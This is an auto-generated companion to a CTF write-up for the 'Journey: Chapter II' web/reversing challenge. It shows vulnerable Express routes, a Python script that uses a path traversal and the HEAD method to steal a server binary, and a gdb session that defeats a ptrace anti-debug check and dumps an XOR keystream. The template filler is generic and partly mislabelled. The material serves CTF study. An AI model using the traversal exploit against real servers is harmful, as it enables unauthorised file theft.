# Journey: Chapter II (web/re, 384+31 pts, 5 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7532BD3272CB1D2C`
> Repository: p4-team/ctf
> Original path: 2020-05-10-spam-and-flags-teaser/journey2/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/journey2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 2020 05 10 Spam And Flags Teaser
**Difficulty:** 

## Description

Public 2020 05 10 spam and flags teaser write-up for Journey: Chapter II (web/re, 384+31 pts, 5 solves).

## Concept

Public 2020 05 10 spam and flags teaser write-up for Journey: Chapter II (web/re, 384+31 pts, 5 solves).

## Objective

Reproduce the documented solution for Journey: Chapter II (web/re, 384+31 pts, 5 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, gdb, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

    Don't forget to practice remembering your Security Key PIN code with the ./admin-tool tool!

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
app.get('/share', async function (req, res) {
    if (!req.session.username)
        res.send({ err: 'not logged in' })
  
    const favList = favDb.get(req.session.username)
    if (!favList || favList.length === 0)
        res.send({ err: 'favorites list is empty' })

    const result = {}
    for (const favPath of favList) {
        const [type, name] = path.relative(CONTENT_DB_PATH, favPath).split(path.sep)
        result[type] = result[type] || {}
        result[type][name.replace(".txt", "")] = fs.readFileSync(`${CONTENT_DB_PATH}/${type}/${name}`, "latin1")
    }
    const favId = crypto.randomBytes(8).toString("hex")
    await db.put(`fav_${favId}`, result)
    favDb.set(req.session.username, [])
    res.send({ favId })
})
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
app.get('/favorite', async function (req, res) {
    if (!req.session.username)
        res.send({ err: 'not logged in' })

    const { type, name, unfav } = req.query
    if (type !== "book" && type !== "quote")
        res.send({ err: 'invalid type' })

    if (name.includes("/") || name.includes(".."))
        res.send({ err: 'invalid name' })

    const itemPath = `${CONTENT_DB_PATH}/${type}/${name}.txt`
    if (!fs.existsSync(itemPath))
        res.send({ err: 'not found' })
      
    const favs = favDb.get(req.session.username) || []
    if (unfav)
        favs = favs.filter(x => x !== itemPath)
    else    
        favs.push(itemPath)
      
    favDb.set(req.session.username, favs)
    res.send({ success: true })
})
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```javascript
if (req.method === 'HEAD') {
  // skip body for HEAD
  this.end();
} else {
  // respond
  this.end(chunk, encoding);
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from requests import Session
from uuid import uuid4
s = Session()
rando = str(uuid4())
print(s.post("http://journey.ctf.spamandhex.com/register", json={"password": rando, "username": rando}).content)
print(s.post("http://journey.ctf.spamandhex.com/login", json={"password": rando, "username": rando}).content)
data = {
    "type": "quote",
    "name": "../../admin-tool/x",
}
print(s.head('http://journey.ctf.spamandhex.com/favorite', params=data).content)
fav = s.get("http://journey.ctf.spamandhex.com/share").json()['favId']
print(fav)
data = (s.get('http://journey.ctf.spamandhex.com/favorites?type=..&favId=' + fav).json())
open('admin-tool', 'wb').write(data['admin-tool'].encode('latin1'))
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
(gdb) b ptrace
Breakpoint 1 at 0x4005c0
(gdb) r
Starting program: /home/kuba/spamandhex/admin-tool
Journey: PIN Recovery Tool

  "All journeys have secret destinations of which the traveler is unaware."

                                                                    - Martin Buber

PIN recovery: I will tell if you still know the correct PIN or not, so you won't forget it even if you don't use it regularly. That's a great way of recovery I think!

Breakpoint 1, 0x00007ffff7eff210 in ptrace ()
   from /gnu/store/1y7g7kj3zxg2p90g692wybqh9b6gv7q2-glibc-2.31/lib/libc.so.6
(gdb) fin
Run till exit from #0  0x00007ffff7eff210 in ptrace ()
   from /gnu/store/1y7g7kj3zxg2p90g692wybqh9b6gv7q2-glibc-2.31/lib/libc.so.6
0x0000000000400976 in ?? ()
(gdb) x/10i $rip
=> 0x400976:    cmp    $0xffffffffffffffff,%rax
   0x40097a:    jne    0x40098f
   0x40097c:    lea    0x1e5(%rip),%rdi        # 0x400b68
   0x400983:    callq  0x400570 
   0x400988:    mov    $0x1,%eax
   0x40098d:    jmp    0x400994
   0x40098f:    mov    $0x0,%eax
   0x400994:    pop    %rbp
   0x400995:    retq
   0x400996:    push   %rbp
(gdb) p $rax
$1 = -1
(gdb) set $rax=0
(gdb) b *0x400a62
Breakpoint 2 at 0x400a62
(gdb) c
Continuing.
What's your PIN? AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

Breakpoint 2, 0x0000000000400a62 in ?? ()
(gdb) x/32xb 0x602160
0x602160:       0x65    0xbe    0xb8    0x98    0x7b    0x9e    0xf7    0xf9
0x602168:       0x07    0xf6    0x07    0x75    0xa9    0x94    0x44    0x62
0x602170:       0xfc    0x9e    0x47    0x41    0x9d    0x8d    0xa4    0x0f
0x602178:       0x13    0x86    0x17    0x3b    0x3f    0x82    0x82    0x69
(gdb) dump memory stream.bin 0x602160 0x602200
```

## Source

- Repository: `p4-team/ctf`
- Path: `2020-05-10-spam-and-flags-teaser/journey2/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/journey2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
